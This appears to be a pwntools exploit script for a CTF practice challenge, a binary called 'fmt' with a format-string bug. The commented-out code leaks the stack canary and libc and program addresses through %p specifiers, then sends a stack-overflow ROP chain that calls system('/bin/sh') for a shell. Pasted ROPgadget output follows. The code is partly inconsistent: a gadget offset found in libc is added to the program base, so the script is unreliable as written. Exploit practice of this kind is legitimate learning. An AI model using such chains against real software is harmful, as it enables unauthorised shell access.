#!/usr/bin/env python3
# fmt题目的特色是有类似于printf(buf);这样的漏洞语句。
# 正确的写法是这样的：printf("%s", user_input)
# 上方的写法可能导致一些可怕的错误。
from pwn import *

context (os='linux',arch='amd64',log_level='debug')
context.terminal = ['gnome-terminal', '--', 'sh', '-c']
p = process('./fmt')
elf=ELF("./fmt")
libc=ELF('./libc.so.6')
def debug(x=''):
    gdb.attach(p,x)
    pause()

# p.recvuntil(b"Stage 1: Tell me your name (Format String)\n")
# # debug()
# p.send(b"%11$paa%17$paa%9$paa\n")
# p.recvuntil(b"Hello, ")
# leak_data=p.recv(18)
# canary=int(leak_data,16)
# p.recvuntil('aa')
# leak_data=p.recv(14)
# base_leak=int(leak_data,16)
# p.recvuntil('aa')
# leak_data=p.recv(14)
# prog_leak=int(leak_data,16)
# # print(hex(canary))
# # print(hex(base_leak))
# # print(hex(prog_leak))

# prog_base = prog_leak - (elf.symbols['init'] + 117)
# libc_base = base_leak - 0x21ca   # 你得到的 offset
# system = libc_base + libc.sym['system']
# binsh = libc_base + next(libc.search(b'/bin/sh'))

# pop_rdi= prog_base + 0x10f78b
# payload2 = b'A'*0x28 + p64(canary) + b'A'*8 + p64(pop_rdi) + p64(binsh) + p64(system)
# p.sendlineafter(b"Stage 2: Leave your payload (Stack Overflow)\n", payload2)
# p.interactive()


# 0x7fb6268aa000

# npusec@ubuntu:~/Desktop/CTF/npuctf/fmt预习题$ ROPgadget --binary ./libc.so.6 --only "pop|ret" | grep rdi
# 0x000000000002a873 : pop rdi ; pop rbp ; ret
# 0x00000000001587a8 : pop rdi ; pop rbx ; pop r12 ; pop r13 ; pop r14 ; pop rbp ; ret
# 0x000000000010f78b : pop rdi ; ret
